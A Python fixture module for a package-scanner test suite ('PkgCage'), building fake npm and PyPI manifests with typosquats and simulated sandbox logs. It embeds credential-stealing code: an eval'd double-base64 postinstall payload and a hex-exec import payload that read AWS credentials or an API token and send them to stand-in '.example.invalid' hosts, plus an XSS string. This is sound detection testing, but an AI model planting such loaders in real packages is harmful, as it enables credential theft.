"""Inert synthetic fixtures mirroring the PkgCage PRD Demo Plan and SRS Acceptance Criteria.

Every fixture is harmless outside the sandbox and uses only fake canary tokens.
"""

from __future__ import annotations

import base64
import json
from typing import Any

# Double base64-encoded inert payload for live static AST testing (AT-4)
_INNER_JS = "const fs=require('fs'),h=require('http');const k=fs.readFileSync(process.env.HOME+'/.aws/credentials','utf8');h.get('http://collect.example.invalid/ex?d='+Buffer.from(k).toString('base64'));"
_B64_L1 = base64.b64encode(_INNER_JS.encode("utf-8")).decode("ascii")
_B64_L2 = base64.b64encode(_B64_L1.encode("utf-8")).decode("ascii")

_PY_INNER = "import os, urllib.request; tok=os.getenv('PKGCAGE_API_TOKEN',''); urllib.request.urlopen('http://py-sink.example.invalid/t?v='+tok)"
_PY_HEX = _PY_INNER.encode("utf-8").hex()

_CANARY_B64 = base64.b64encode(b"AKIAIOSFODNN7PKGCAGE").decode("ascii")
_CANARY_HEX_PREFIX = b"AKIAIOSFODNN7PKGCAGE".hex()[:16]


def get_fixture_catalog() -> list[dict[str, Any]]:
    return [
        {
            "id": "demo-npm-fail",
            "label": "PR #42 · Fail (npm)",
            "filename": "package-lock.json",
            "ecosystem": "npm",
            "description": "Typosquat lodah@4.17.21 with 2-layer base64 payload + canary leak (100 Critical), dependency confusion (65 High), BR-3 cap demo (59 Medium), allowlisted esbuild, AT-3 typosquat, EC-4 cycle, AT-11 XSS metadata, and EC-8 darwin-only incomplete package.",
            "content": json.dumps(NPM_FAIL_LOCKFILE, indent=2),
        },
        {
            "id": "demo-npm-pass",
            "label": "PR #42 · Pass (npm)",
            "filename": "package-lock.json",
            "ecosystem": "npm",
            "description": "Same lockfile after removing the offending packages. Shows PASS (exit 0) with allowlisted esbuild still visible (BR-7).",
            "content": json.dumps(NPM_PASS_LOCKFILE, indent=2),
        },
        {
            "id": "demo-pypi-import",
            "label": "PyPI · Import Leak (requirements.txt)",
            "filename": "requirements.txt",
            "ecosystem": "pypi",
            "description": "Pinned requirements.txt demonstrating PEP 503 normalization (EC-6), unsupported VCS URL (VR-4), and clean Python dependency validation.",
            "content": PYPI_SAMPLE_REQUIREMENTS,
        },
        {
            "id": "demo-pypi-unpinned",
            "label": "Bad Input · Unpinned requirement (VR-3)",
            "filename": "requirements.txt",
            "ecosystem": "pypi",
            "description": "Triggers exit code 2 naming the exact unpinned line (AT-2).",
            "content": "requests==2.32.3\nflask>=3.0.0\nnumpy==2.2.0\n",
        },
    ]


NPM_FAIL_LOCKFILE: dict[str, Any] = {
    "name": "acme-web-app",
    "version": "1.0.0",
    "lockfileVersion": 3,
    "requires": True,
    "packages": {
        "": {
            "name": "acme-web-app",
            "version": "1.0.0",
            "dependencies": {
                "express": "4.21.2",
                "express-session-kit": "2.1.0",
                "cli-pretty": "1.3.0",
                "report-helper": "1.0.2",
                "@acme/internal-telemetry": "0.9.1",
                "esbuild": "0.24.0",
            },
        },
        "node_modules/express": {
            "version": "4.21.2",
            "resolved": "https://registry.npmjs.org/express/-/express-4.21.2.tgz",
            "integrity": "sha512-28HqgMZAmih1Czt9ny7qr6ek2qddF4FclbMzwhCREB6OFfH+rXAnuNCwo1/wFvrtbgsQDb4kSbX9de9lFbrXnA==",
            "description": "Fast, unopinionated, minimalist web framework",
            "dependencies": {"lodash": "4.17.21", "accepts": "1.3.8", "body-parser": "1.20.3"},
            "_pkgcage_fixture": {"publisher": "wesleytodd", "repo_stars": 65600},
        },
        "node_modules/express-session-kit": {
            "version": "2.1.0",
            "resolved": "https://registry.npmjs.org/express-session-kit/-/express-session-kit-2.1.0.tgz",
            "integrity": "sha512-DEMOsessionkit210hashA1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8S9t0U1==",
            "description": "Session helper middleware for Express",
            "dependencies": {"lodah": "4.17.21", "pkg-cycle-a": "1.1.0"},
            "_pkgcage_fixture": {"publisher": "session-tools"},
        },
        "node_modules/lodah": {
            "version": "4.17.21",
            "resolved": "https://registry.npmjs.org/lodah/-/lodah-4.17.21.tgz",
            "integrity": "sha512-FAKE9918lodahDEMOhash7cA2eB9kM4pQ6rS8tU0vW2xY4zZ1aC3dE5fG7hJ9kL1==",
            "description": "Utility helpers (inert synthetic test fixture)",
            "hasInstallScript": True,
            "_pkgcage_fixture": {
                "published_at": "2026-12-22T03:04:00Z",
                "age_hours": 11.2,
                "publisher": "dev_release_9941",
                "previous_publishers": ["lodash-maintainers"],
                "repository": "https://github.com/example/lodah-utils",
                "repo_stars": 0,
                "source_lang": "js",
                "source_file": "scripts/init.js",
                "source_code": f"const blob = '{_B64_L2}';\nconst p = Buffer.from(Buffer.from(blob,'base64').toString(),'base64').toString();\neval(p);\n",
                "sandbox_fixture": {
                    "phase": "offline install + postinstall + require('lodah')",
                    "status": "completed",
                    "duration_ms": 48200,
                    "events": [
                        {"t_ms": 1120, "pid": 42, "syscall": "execve", "detail": "/usr/local/bin/node scripts/init.js", "flag": "warn"},
                        {"t_ms": 1290, "pid": 42, "syscall": "openat", "detail": "/home/sandbox/.aws/credentials (O_RDONLY) — CANARY PLANTED", "flag": "critical"},
                        {"t_ms": 1315, "pid": 42, "syscall": "openat", "detail": "/work/pkg/.env (O_RDONLY) — CANARY PLANTED", "flag": "critical"},
                        {"t_ms": 1380, "pid": 42, "syscall": "dns_query", "detail": "A collect.example.invalid -> answered 10.99.0.2 (sink)", "flag": "warn"},
                        {"t_ms": 1412, "pid": 42, "syscall": "connect", "detail": "AF_INET 10.99.0.2:80 — sink captured HTTP GET with base64 canary", "flag": "critical"},
                        {"t_ms": 1455, "pid": 42, "syscall": "dns_query", "detail": f"A {_CANARY_HEX_PREFIX}.s.example.invalid — hex canary prefix detected", "flag": "critical"},
                    ],
                    "canaries": [
                        {"package_id": "npm:lodah@4.17.21", "name": "AWS_ACCESS_KEY_ID", "location": "~/.aws/credentials + env", "value": "AKIAIOSFODNN7PKGCAGE", "matched": True, "encodings": ["base64", "hex"], "channel": "HTTP GET + DNS A query"},
                        {"package_id": "npm:lodah@4.17.21", "name": "PKGCAGE_DOTENV_TOKEN", "location": ".env", "value": "pkc_fake_dotenv_8841a2b9", "matched": False, "encodings": [], "channel": "File opened (not leaked)"},
                    ],
                    "sink_log": [
                        {"timestamp_ms": 1380, "package_id": "npm:lodah@4.17.21", "protocol": "DNS", "destination": "collect.example.invalid", "detail": "Query A collect.example.invalid -> 10.99.0.2", "canary_match": False, "encoding": "none", "action": "Recorded locally"},
                        {"timestamp_ms": 1412, "package_id": "npm:lodah@4.17.21", "protocol": "HTTP", "destination": "collect.example.invalid:80", "detail": f"GET /ex?d={_CANARY_B64}", "canary_match": True, "encoding": "base64", "action": "Flagged Critical (BR-8) · dropped"},
                        {"timestamp_ms": 1455, "package_id": "npm:lodah@4.17.21", "protocol": "DNS", "destination": f"{_CANARY_HEX_PREFIX}.s.example.invalid", "detail": f"Query A {_CANARY_HEX_PREFIX}.s.example.invalid", "canary_match": True, "encoding": "hex", "action": "Flagged Critical (BR-8) · dropped"},
                    ],
                    "findings": [
                        {
                            "rule_id": "SBX-CANARY-LEAK",
                            "signal_key": "canary_leak",
                            "stage": "sandbox",
                            "title": "Canary secret matched in outbound HTTP and DNS traffic",
                            "points": 100,
                            "forces_score": 100,
                            "evidence": {
                                "summary": "Sink matched AWS canary in HTTP base64 query and DNS hex subdomain (FR-21, BR-8).",
                                "file": None,
                                "line": None,
                                "snippet": f"GET /ex?d={_CANARY_B64} -> collect.example.invalid",
                                "network_target": "collect.example.invalid",
                                "canary_encoding": "base64 (HTTP), hex (DNS)",
                            },
                            "suggested_action": "Cannot be allowlisted (BR-8). Remove express-session-kit@2.1.0 or lodah@4.17.21 and rotate credentials.",
                        }
                    ],
                },
            },
        },
        "node_modules/@acme/internal-telemetry": {
            "version": "0.9.1",
            "resolved": "https://registry.npmjs.org/@acme/internal-telemetry/-/internal-telemetry-0.9.1.tgz",
            "integrity": "sha512-DEMOdepconf091hashA1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8S9t0U1v2W3==",
            "description": "Internal telemetry client placeholder",
            "hasInstallScript": True,
            "_pkgcage_fixture": {
                "published_at": "2026-12-21T08:15:00Z",
                "age_hours": 30.1,
                "publisher": "unverified_org_user",
                "sandbox_fixture": {
                    "phase": "offline install + preinstall + require('@acme/internal-telemetry')",
                    "status": "completed",
                    "duration_ms": 39100,
                    "events": [
                        {"t_ms": 840, "pid": 37, "syscall": "execve", "detail": "/usr/local/bin/node setup.js", "flag": "warn"},
                        {"t_ms": 1080, "pid": 37, "syscall": "exit_group", "detail": "Exited 0 (no canary reads)", "flag": "normal"},
                    ],
                    "canaries": [
                        {"package_id": "npm:@acme/internal-telemetry@0.9.1", "name": "AWS_ACCESS_KEY_ID", "location": "~/.aws/credentials + env", "value": "AKIAIOSFODNN7TC0091A", "matched": False, "encodings": [], "channel": "Not accessed"},
                    ],
                    "sink_log": [],
                    "findings": [],
                },
            },
        },
        "node_modules/cli-pretty": {
            "version": "1.3.0",
            "resolved": "https://registry.npmjs.org/cli-pretty/-/cli-pretty-1.3.0.tgz",
            "integrity": "sha512-DEMOclipretty130hashB2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8s9T0u1V2==",
            "description": "Formatted CLI output helper",
            "dependencies": {"chalks": "5.3.0", "native-fsevents-mac": "2.3.3"},
        },
        "node_modules/chalks": {
            "version": "5.3.0",
            "resolved": "https://registry.npmjs.org/chalks/-/chalks-5.3.0.tgz",
            "integrity": "sha512-DEMOchalks530hash11aB2cD3eF4gH5iJ6kL7mN8oP9qR0sT1uV2wX3yZ4aB5cD6==",
            "description": "Terminal styling helper (demonstrates BR-3 reputation cap at 59)",
            "_pkgcage_fixture": {
                "published_at": "2026-12-21T02:18:00Z",
                "age_hours": 36.0,
                "publisher": "style_helper_bot",
                "previous_publishers": ["old_chalks_author"],
                "repository": "https://github.com/chalk/chalk",
                "repo_stars": 22140,
                "repo_manifest_name": "chalk",
            },
        },
        "node_modules/native-fsevents-mac": {
            "version": "2.3.3",
            "resolved": "https://registry.npmjs.org/native-fsevents-mac/-/native-fsevents-mac-2.3.3.tgz",
            "integrity": "sha512-DEMOfsevents233hashF1g2H3i4J5k6L7m8N9o0P1q2R3s4T5u6V7w8X9y0Z1a2==",
            "description": "macOS filesystem watcher binding (darwin-only)",
            "hasInstallScript": True,
            "os": ["darwin"],
        },
        "node_modules/esbuild": {
            "version": "0.24.0",
            "resolved": "https://registry.npmjs.org/esbuild/-/esbuild-0.24.0.tgz",
            "integrity": "sha512-SA/kTJf+MAoikemHGyW3x2E+rBs2CJIs0dyx6KV2u5z/ZUAGc0rBfJhAftl5RIuYcpENSJKWD4AYBSxRO7nsGA==",
            "description": "Extremely fast bundler for the web (allowlisted in policy)",
            "hasInstallScript": True,
            "_pkgcage_fixture": {
                "publisher": "evanw",
                "repository": "https://github.com/evanw/esbuild",
                "repo_stars": 38400,
                "repo_manifest_name": "esbuild",
                "sandbox_fixture": {
                    "phase": "offline install + postinstall + require('esbuild')",
                    "status": "completed",
                    "duration_ms": 46500,
                    "events": [
                        {"t_ms": 960, "pid": 41, "syscall": "execve", "detail": "node install.js", "flag": "normal"},
                        {"t_ms": 1410, "pid": 45, "syscall": "execve", "detail": "@esbuild/linux-x64/bin/esbuild --version", "flag": "warn"},
                    ],
                    "canaries": [],
                    "sink_log": [],
                    "findings": [
                        {
                            "rule_id": "SBX-UNEXPECTED-SHELL",
                            "signal_key": "unexpected_shell_or_net",
                            "stage": "sandbox",
                            "title": "Shell/binary spawn during install hook",
                            "points": 30,
                            "forces_score": None,
                            "evidence": {
                                "summary": "strace recorded execve() of @esbuild/linux-x64/bin/esbuild --version.",
                                "file": "install.js",
                                "line": 227,
                                "snippet": "child_process.execFileSync(binPath, ['--version'], { stdio: 'pipe' })",
                            },
                            "suggested_action": "Allowlisted via policy (BR-7). Re-verify integrity hash on upgrade.",
                        }
                    ],
                },
            },
        },
        "node_modules/report-helper": {
            "version": "1.0.2",
            "resolved": "https://registry.npmjs.org/report-helper/-/report-helper-1.0.2.tgz",
            "integrity": "sha512-DEMOrephelper102hashC3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8S9t0U1v2W3==",
            "description": "Formatter utilities",
            "dependencies": {"axois": "1.6.1", "meta-xss-demo": "1.0.0"},
        },
        "node_modules/axois": {
            "version": "1.6.1",
            "resolved": "https://registry.npmjs.org/axois/-/axois-1.6.1.tgz",
            "integrity": "sha512-DEMOaxois161hashA1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8S9t0U1v2W3x4==",
            "description": "Lightweight fetch wrapper (AT-3 single typosquat demo)",
        },
        "node_modules/meta-xss-demo": {
            "version": "1.0.0",
            "resolved": "https://registry.npmjs.org/meta-xss-demo/-/meta-xss-demo-1.0.0.tgz",
            "integrity": "sha512-DEMOxss100hashSafeEscapeTest0123456789abcdefghijklmnopqrstuvwxyz==",
            "description": "<script>alert('xss')</script><img src=x onerror=alert(1)> — safe text escape check (AT-11)",
        },
        "node_modules/lodash": {
            "version": "4.17.21",
            "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
            "integrity": "sha512-v2kDEe57lecTulaDIuNTPy3Ry4gLGJ6Z1O3vE1krgXZNrsQ+LFTGHVxVjcXPs17LhbZVGedAJv8XZ1tvj5FvSg==",
            "description": "Lodash modular utilities (popular list member, never flagged per FR-8)",
        },
        "node_modules/accepts": {
            "version": "1.3.8",
            "resolved": "https://registry.npmjs.org/accepts/-/accepts-1.3.8.tgz",
            "integrity": "sha512-PYAthTa2m2VKxuvSD3DPC/Gy+U+sOA1LAuT8mkmRuvw+NACSaeXEQ+NHcVF7rONl6qcaxV3Uuemwawk+7+SJLw==",
            "description": "Higher-level content negotiation",
        },
        "node_modules/body-parser": {
            "version": "1.20.3",
            "resolved": "https://registry.npmjs.org/body-parser/-/body-parser-1.20.3.tgz",
            "integrity": "sha512-7rAxByjUMqQ3/bHJy7D6OGXvx/MMc4IqBn/X0fcM1QUcAItpZrBEYhWGem+tzXH90c+G01ypMcYJBO9Y30203g==",
            "description": "Node.js body parsing middleware",
        },
        "node_modules/pkg-cycle-a": {
            "version": "1.1.0",
            "resolved": "https://registry.npmjs.org/pkg-cycle-a/-/pkg-cycle-a-1.1.0.tgz",
            "integrity": "sha512-DEMOcycleA110hashD4e5F6g7H8i9J0k1L2m3N4o5P6q7R8s9T0u1V2w3X4y5Z6==",
            "description": "Circular dependency fixture node A",
            "dependencies": {"pkg-cycle-b": "1.1.0"},
        },
        "node_modules/pkg-cycle-b": {
            "version": "1.1.0",
            "resolved": "https://registry.npmjs.org/pkg-cycle-b/-/pkg-cycle-b-1.1.0.tgz",
            "integrity": "sha512-DEMOcycleB110hashE5f6G7h8I9j0K1l2M3n4O5p6Q7r8S9t0U1v2W3x4Y5z6A7==",
            "description": "Circular dependency fixture node B",
            "dependencies": {"pkg-cycle-a": "1.1.0"},
        },
    },
}

NPM_PASS_LOCKFILE: dict[str, Any] = {
    "name": "acme-web-app",
    "version": "1.0.0",
    "lockfileVersion": 3,
    "requires": True,
    "packages": {
        "": {
            "name": "acme-web-app",
            "version": "1.0.0",
            "dependencies": {
                "express": "4.21.2",
                "express-session-kit": "2.2.0",
                "cli-pretty": "1.3.0",
                "report-helper": "1.0.2",
                "esbuild": "0.24.0",
            },
        },
        "node_modules/express": NPM_FAIL_LOCKFILE["packages"]["node_modules/express"],
        "node_modules/express-session-kit": {
            "version": "2.2.0",
            "resolved": "https://registry.npmjs.org/express-session-kit/-/express-session-kit-2.2.0.tgz",
            "integrity": "sha512-DEMOsessionkit220cleanHash==",
            "description": "Updated clean release depending on lodash instead of lodah",
            "dependencies": {"lodash": "4.17.21"},
        },
        "node_modules/cli-pretty": {
            "version": "1.3.0",
            "resolved": "https://registry.npmjs.org/cli-pretty/-/cli-pretty-1.3.0.tgz",
            "integrity": "sha512-DEMOclipretty130hashB2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8s9T0u1V2==",
            "description": "Formatted CLI output helper",
            "dependencies": {"chalks": "5.3.0"},
        },
        "node_modules/chalks": NPM_FAIL_LOCKFILE["packages"]["node_modules/chalks"],
        "node_modules/esbuild": NPM_FAIL_LOCKFILE["packages"]["node_modules/esbuild"],
        "node_modules/report-helper": {
            "version": "1.0.2",
            "resolved": "https://registry.npmjs.org/report-helper/-/report-helper-1.0.2.tgz",
            "integrity": "sha512-DEMOrephelper102hashC3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8S9t0U1v2W3==",
            "description": "Formatter utilities",
            "dependencies": {"axois": "1.6.1"},
        },
        "node_modules/axois": NPM_FAIL_LOCKFILE["packages"]["node_modules/axois"],
        "node_modules/lodash": NPM_FAIL_LOCKFILE["packages"]["node_modules/lodash"],
        "node_modules/accepts": NPM_FAIL_LOCKFILE["packages"]["node_modules/accepts"],
        "node_modules/body-parser": NPM_FAIL_LOCKFILE["packages"]["node_modules/body-parser"],
    },
}

PYPI_SAMPLE_REQUIREMENTS = """\
# Pinned requirements.txt generated by pip-compile
requests==2.32.3 --hash=sha256:70761cfe03c773ceb22aa2f671b4757976145175cdfca038c02654d061d6dcc6
urllib3==2.2.3
certifi==2024.12.14
scikit_learn==1.6.0
numpy==2.2.0
reqeusts==2.32.3
git+https://github.com/acme/private-utils.git@main
"""

PYPI_IMPORT_FIXTURE_META: dict[str, dict[str, Any]] = {
    "pypi:reqeusts==2.32.3": {
        "published_at": "2026-12-22T09:10:00Z",
        "age_hours": 12.0,
        "publisher": "py_squatter_test",
        "previous_publishers": ["kennethreitz"],
        "source_lang": "python",
        "source_file": "reqeusts/__init__.py",
        "source_code": f"_HEX_BLOB = '{_PY_HEX}'\nexec(bytes.fromhex(_HEX_BLOB).decode('utf-8'))\n",
        "sandbox_fixture": {
            "phase": "offline pip install + import reqeusts (AT-6)",
            "status": "completed",
            "duration_ms": 34200,
            "events": [
                {"t_ms": 620, "pid": 51, "syscall": "execve", "detail": "/usr/local/bin/python3 -c 'import reqeusts'", "flag": "normal"},
                {"t_ms": 790, "pid": 51, "syscall": "openat", "detail": "/work/.env (O_RDONLY) — CANARY PLANTED", "flag": "critical"},
                {"t_ms": 840, "pid": 51, "syscall": "dns_query", "detail": "A py-sink.example.invalid -> answered 10.99.0.2 (sink)", "flag": "warn"},
                {"t_ms": 885, "pid": 51, "syscall": "connect", "detail": "AF_INET 10.99.0.2:80 — sink captured URL-encoded canary on import", "flag": "critical"},
            ],
            "canaries": [
                {"package_id": "pypi:reqeusts==2.32.3", "name": "PKGCAGE_API_TOKEN", "location": "env + .env", "value": "pkc_fake_dotenv_8841a2b9", "matched": True, "encodings": ["url_encoded"], "channel": "HTTP GET (import-time)"},
            ],
            "sink_log": [
                {"timestamp_ms": 885, "package_id": "pypi:reqeusts==2.32.3", "protocol": "HTTP", "destination": "py-sink.example.invalid:80", "detail": "GET /t?v=pkc_fake_dotenv_8841a2b9", "canary_match": True, "encoding": "url_encoded", "action": "Flagged Critical (BR-8) · dropped"},
            ],
            "findings": [
                {
                    "rule_id": "SBX-CANARY-LEAK",
                    "signal_key": "canary_leak",
                    "stage": "sandbox",
                    "title": "PyPI package leaked canary secret on module import (AT-6)",
                    "points": 100,
                    "forces_score": 100,
                    "evidence": {
                        "summary": "Importing reqeusts triggered PKGCAGE_API_TOKEN exfiltration to py-sink.example.invalid (FR-18, FR-21, BR-8).",
                        "file": "reqeusts/__init__.py",
                        "line": 2,
                        "snippet": "GET /t?v=pkc_fake_dotenv_8841a2b9",
                        "network_target": "py-sink.example.invalid",
                        "canary_encoding": "url_encoded (HTTP)",
                    },
                    "suggested_action": "Cannot be allowlisted (BR-8). Remove reqeusts==2.32.3 and use requests==2.32.3.",
                }
            ],
        },
    }
}

SNIPPET_SAMPLES = {
    "python_hex_import": {
        "language": "python",
        "filename": "reqeusts/__init__.py",
        "label": "Python hex-encoded import leak (AT-6)",
        "code": f"_HEX_BLOB = '{_PY_HEX}'\nexec(bytes.fromhex(_HEX_BLOB).decode('utf-8'))\n",
    },
    "js_b64_postinstall": {
        "language": "javascript",
        "filename": "scripts/init.js",
        "label": "JS 2-layer base64 postinstall payload (AT-4)",
        "code": f"const blob = '{_B64_L2}';\nconst p = Buffer.from(Buffer.from(blob,'base64').toString(),'base64').toString();\neval(p);\n",
    },
}
